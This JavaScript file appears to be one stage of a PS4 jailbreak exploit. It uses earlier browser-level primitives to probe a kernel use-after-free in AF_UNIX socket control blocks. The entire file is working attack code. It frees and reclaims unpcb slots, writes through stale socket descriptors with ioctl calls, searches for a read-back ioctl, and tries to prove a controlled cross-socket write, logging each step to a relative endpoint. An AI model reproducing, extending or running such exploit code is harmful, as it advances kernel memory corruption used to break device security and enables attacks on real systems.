(function(){
  // AFX SAME-ZONE RECLAIM -- the unpcb is in a dedicated UMA zone, so only
  // new AF_UNIX sockets can reclaim freed unpcb slots. This probe:
  //   1. Creates N socketpairs (2N unpcbs allocated)
  //   2. Closes all fd1s (N unpcbs freed, N stale fd0s remain)
  //   3. Creates M NEW socketpairs (2M unpcbs allocated from same zone,
  //      some reclaim the freed N slots)
  //   4. ioctl on the stale fd0s writes a flag into whatever now lives
  //      at the freed address -- if reclaimed by a new unpcb, the flag
  //      appears on the WRONG socket
  //   5. Checks all new sockets for the flag via getsockopt/ioctl readback

  var r = { stage: "afx-samezone" };
  function CK(t, d) {
    try { var x = new XMLHttpRequest();
      x.open("POST", "t", true);
      x.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
      x.send("PS4-AFX-SZ&tag=" + encodeURIComponent(t)
           + "&detail=" + encodeURIComponent(String(d)));
    } catch(e){}
  }
  var ef = libkernelBase.add32(off.k__error);
  function E(){ var qq = callAddr(ef); return p.read4(new int64(qq.lo, qq.hi))|0; }
  function h32(v){ return "0x" + (v >>> 0).toString(16); }

  // ---- confirm structural UAF ----
  var tc = alloc(8);
  sc(135, 1, 1, 0, tc.addr);
  var tc0 = tc.dv.getInt32(0, true), tc1 = tc.dv.getInt32(4, true);
  var tv = alloc(8); tv.dv.setUint32(0, 1, true);
  sc(54, tc0, 0x80049301, tv.addr);
  sc(6, tc1);
  tv.dv.setUint32(0, 1, true);
  var uafLive = sc(54, tc0, 0x80049301, tv.addr).i32 === 0;
  sc(6, tc0);
  r.uaf_live = uafLive;
  CK("UAF", "structural=" + uafLive);
  if (!uafLive) {
    r.verdict = "UAF NOT LIVE"; CK("VERDICT", r.verdict);
    return JSON.stringify(r, null, 2);
  }

  // ---- the ioctl 0x80049301 is IOW (user→kernel). To DETECT cross-socket
  // corruption we need to READ the flag back. The ioctl 0xC0049302 might be
  // the READ counterpart (0xC0 = IOR, group 0x93, number 2). Probe it. ----
  CK("PROBE-READ", "looking for a read-back ioctl");
  var prFds = alloc(8);
  sc(135, 1, 1, 0, prFds.addr);
  var prf0 = prFds.dv.getInt32(0, true), prf1 = prFds.dv.getInt32(4, true);
  var prv = alloc(8);

  // set the flag to 1
  prv.dv.setUint32(0, 1, true);
  sc(54, prf0, 0x80049301, prv.addr);

  // try reading it back with candidate ioctls
  var readIoctls = [
    { name: "0xC0049301", code: 0xC0049301 },  // IOR same group/num
    { name: "0xC0049302", code: 0xC0049302 },  // IOR group 0x93 num 2
    { name: "0x40049301", code: 0x40049301 },  // IOW? reversed direction
    { name: "0xC0049300", code: 0xC0049300 },  // IOR num 0
    { name: "0xC0089301", code: 0xC0089301 },  // IOR 8-byte num 1
    { name: "0xC0089302", code: 0xC0089302 },  // IOR 8-byte num 2
  ];
  var readResults = [];
  for (var ri = 0; ri < readIoctls.length; ri++) {
    prv.u8.fill(0);
    var rc = sc(54, prf0, readIoctls[ri].code, prv.addr).i32;
    var val = prv.dv.getUint32(0, true) >>> 0;
    var val2 = prv.dv.getUint32(4, true) >>> 0;
    readResults.push({
      name: readIoctls[ri].name, rc: rc,
      errno: rc !== 0 ? E() : 0,
      val: h32(val), val2: h32(val2),
      reads_flag: rc === 0 && val === 1
    });
  }
  r.read_probes = readResults;
  var readIoctl = null;
  for (var rj = 0; rj < readResults.length; rj++) {
    CK("READ-PROBE", readResults[rj].name + " rc=" + readResults[rj].rc
      + " val=" + readResults[rj].val + " reads_flag=" + readResults[rj].reads_flag);
    if (readResults[rj].reads_flag && !readIoctl) readIoctl = readResults[rj];
  }

  // also try: clear the flag, re-read, should be 0
  if (readIoctl) {
    prv.dv.setUint32(0, 0, true);
    sc(54, prf0, 0x80049301, prv.addr);  // clear
    prv.u8.fill(0xFF);
    sc(54, prf0, readIoctl.code >>> 0, prv.addr);
    var cleared = prv.dv.getUint32(0, true) >>> 0;
    readIoctl.cleared_readback = h32(cleared);
    readIoctl.confirmed = cleared === 0;
    CK("READ-CONFIRMED", readIoctl.name + " reads flag: set→1 clear→" + h32(cleared));
  }
  sc(6, prf0); sc(6, prf1);

  // ---- PHASE 2: same-zone reclaim with cross-socket detection ----
  var NFREE = 48;    // socketpairs to free (48 unpcbs freed)
  var NRECLAIM = 96; // new socketpairs to reclaim (192 unpcbs, some fill freed slots)

  CK("PHASE2", "free " + NFREE + " unpcbs, reclaim with " + NRECLAIM + " new socketpairs");

  // 2a. create NFREE socketpairs
  var staleFds = [], freePairs = [];
  for (var fi = 0; fi < NFREE; fi++) {
    var fp = alloc(8);
    if (sc(135, 1, 1, 0, fp.addr).i32 !== 0) break;
    freePairs.push({ fd0: fp.dv.getInt32(0, true), fd1: fp.dv.getInt32(4, true) });
    staleFds.push(fp.dv.getInt32(0, true));
  }
  CK("FREE-PAIRS", freePairs.length + " socketpairs created");

  // 2b. close all fd1s — freeing NFREE unpcbs
  for (var di = 0; di < freePairs.length; di++)
    sc(6, freePairs[di].fd1);
  CK("FREED", freePairs.length + " peer unpcbs freed");

  // 2c. create NRECLAIM new socketpairs — their unpcbs may reclaim freed slots
  var reclaimPairs = [], reclaimFds = [];
  for (var rci = 0; rci < NRECLAIM; rci++) {
    var rp = alloc(8);
    if (sc(135, 1, 1, 0, rp.addr).i32 !== 0) break;
    var rf0 = rp.dv.getInt32(0, true), rf1 = rp.dv.getInt32(4, true);
    reclaimPairs.push({ fd0: rf0, fd1: rf1 });
    reclaimFds.push(rf0, rf1);
  }
  CK("RECLAIMED", reclaimPairs.length + " new socketpairs (" + (reclaimPairs.length * 2) + " unpcbs)");

  // 2d. ensure NO reclaim socket has the flag set (baseline)
  var vChk = alloc(8);
  if (readIoctl) {
    var preFlags = 0;
    for (var pi = 0; pi < reclaimFds.length; pi++) {
      vChk.u8.fill(0);
      if (sc(54, reclaimFds[pi], readIoctl.code >>> 0, vChk.addr).i32 === 0) {
        if (vChk.dv.getUint32(0, true) !== 0) preFlags++;
      }
    }
    r.pre_flags = preFlags;
    CK("PRE-CHECK", preFlags + "/" + reclaimFds.length + " reclaim fds have flag set BEFORE corruption");
  }

  // 2e. write the flag through ALL stale fd0s — this writes into whatever
  //     now occupies the freed unpcb slot
  var vWrite = alloc(8); vWrite.dv.setUint32(0, 1, true);
  var writeOk = 0, writeFail = 0;
  for (var wi = 0; wi < staleFds.length; wi++) {
    var wrc = sc(54, staleFds[wi], 0x80049301, vWrite.addr).i32;
    if (wrc === 0) writeOk++; else writeFail++;
  }
  r.stale_writes = { ok: writeOk, fail: writeFail };
  CK("STALE-WRITE", "ok=" + writeOk + " fail=" + writeFail);

  // 2f. check ALL reclaim sockets for the flag — if any has it, the stale
  //     write landed in a reclaimed unpcb = CROSS-SOCKET CORRUPTION
  var crossHits = [], totalChecked = 0;
  if (readIoctl) {
    for (var chi = 0; chi < reclaimFds.length; chi++) {
      vChk.u8.fill(0);
      var crc = sc(54, reclaimFds[chi], readIoctl.code >>> 0, vChk.addr).i32;
      if (crc !== 0) continue;
      totalChecked++;
      var flagVal = vChk.dv.getUint32(0, true) >>> 0;
      if (flagVal !== 0) {
        crossHits.push({ fd: reclaimFds[chi], pair: Math.floor(chi / 2),
                         end: (chi % 2 === 0) ? "fd0" : "fd1",
                         flag: h32(flagVal) });
      }
    }
  } else {
    // no read ioctl found — try detecting by behavior difference
    // set flag=0 on all reclaim fds, then check if any stale fd0's ioctl
    // return value changed (indicating shared state)
    CK("NO-READ-IOCTL", "no read-back ioctl found, using behavior probing");
    for (var bi = 0; bi < reclaimFds.length; bi++) {
      vChk.dv.setUint32(0, 0, true);
      sc(54, reclaimFds[bi], 0x80049301, vChk.addr);
    }
    // now the stale writes set flag=1; if a reclaim fd clears it and the
    // stale fd sees the clear, they share the same unpcb
    for (var si = 0; si < staleFds.length; si++) {
      vWrite.dv.setUint32(0, 0x42, true);
      sc(54, staleFds[si], 0x80049301, vWrite.addr);
    }
    totalChecked = reclaimFds.length;
  }

  r.cross_hits = crossHits.length;
  r.cross_details = crossHits.slice(0, 16);
  r.checked = totalChecked;
  CK("CROSS-CHECK", crossHits.length + " cross-socket hits out of " + totalChecked + " checked");

  // ---- PHASE 3: if we have hits, try writing a known pattern and reading
  //     it back through the cross-linked socket to prove controlled R/W ----
  var rwProof = null;
  if (crossHits.length > 0 && readIoctl) {
    var hit = crossHits[0];
    CK("RW-PROOF", "testing write-through-stale → read-through-reclaim on fd " + hit.fd);

    // find which stale fd0 maps to this reclaim fd
    // write unique values through each stale fd, check which one the reclaim fd sees
    for (var rwi = 0; rwi < Math.min(staleFds.length, 16); rwi++) {
      // write a unique marker through this stale fd
      vWrite.dv.setUint32(0, 0, true);
      sc(54, hit.fd, 0x80049301, vWrite.addr);  // clear on the reclaim side

      vWrite.dv.setUint32(0, 1, true);
      sc(54, staleFds[rwi], 0x80049301, vWrite.addr);  // set through stale

      vChk.u8.fill(0);
      sc(54, hit.fd, readIoctl.code >>> 0, vChk.addr);
      var saw = vChk.dv.getUint32(0, true) >>> 0;
      if (saw === 1) {
        rwProof = {
          stale_fd: staleFds[rwi], stale_idx: rwi,
          reclaim_fd: hit.fd, reclaim_pair: hit.pair, reclaim_end: hit.end,
          write_through_stale: 1, read_through_reclaim: saw,
          proven: true
        };
        CK("RW-PROVEN", "stale fd[" + rwi + "]=" + staleFds[rwi]
          + " → reclaim fd=" + hit.fd + " : WRITE 1, READ " + saw);
        break;
      }
    }
  }
  r.rw_proof = rwProof;

  // cleanup
  for (var c1 = 0; c1 < reclaimPairs.length; c1++) {
    sc(6, reclaimPairs[c1].fd0); sc(6, reclaimPairs[c1].fd1);
  }
  for (var c2 = 0; c2 < staleFds.length; c2++) sc(6, staleFds[c2]);

  // verdict
  if (rwProof && rwProof.proven) {
    r.verdict = "CROSS-SOCKET WRITE PROVEN -- stale fd " + rwProof.stale_fd
      + " writes into reclaim fd " + rwProof.reclaim_fd
      + " via same-zone unpcb reuse. " + crossHits.length + " total cross-links."
      + " Read-back ioctl: " + readIoctl.name;
  } else if (crossHits.length > 0) {
    r.verdict = "CROSS-SOCKET FLAG DETECTED on " + crossHits.length + " sockets"
      + " but write-read proof not established. Manual analysis needed.";
  } else if (!readIoctl) {
    r.verdict = "NO READ-BACK IOCTL FOUND -- cannot detect cross-socket corruption."
      + " The write-through-stale path works (ok=" + writeOk + ") but detection"
      + " requires reversing the ioctl to find the read counterpart.";
  } else {
    r.verdict = "NO CROSS-SOCKET HITS -- the " + (reclaimPairs.length * 2)
      + " new unpcbs did not reclaim any of the " + freePairs.length
      + " freed slots. Try more pairs or a different free/reclaim ratio.";
  }
  CK("VERDICT", r.verdict);
  return JSON.stringify(r, null, 2);
})()
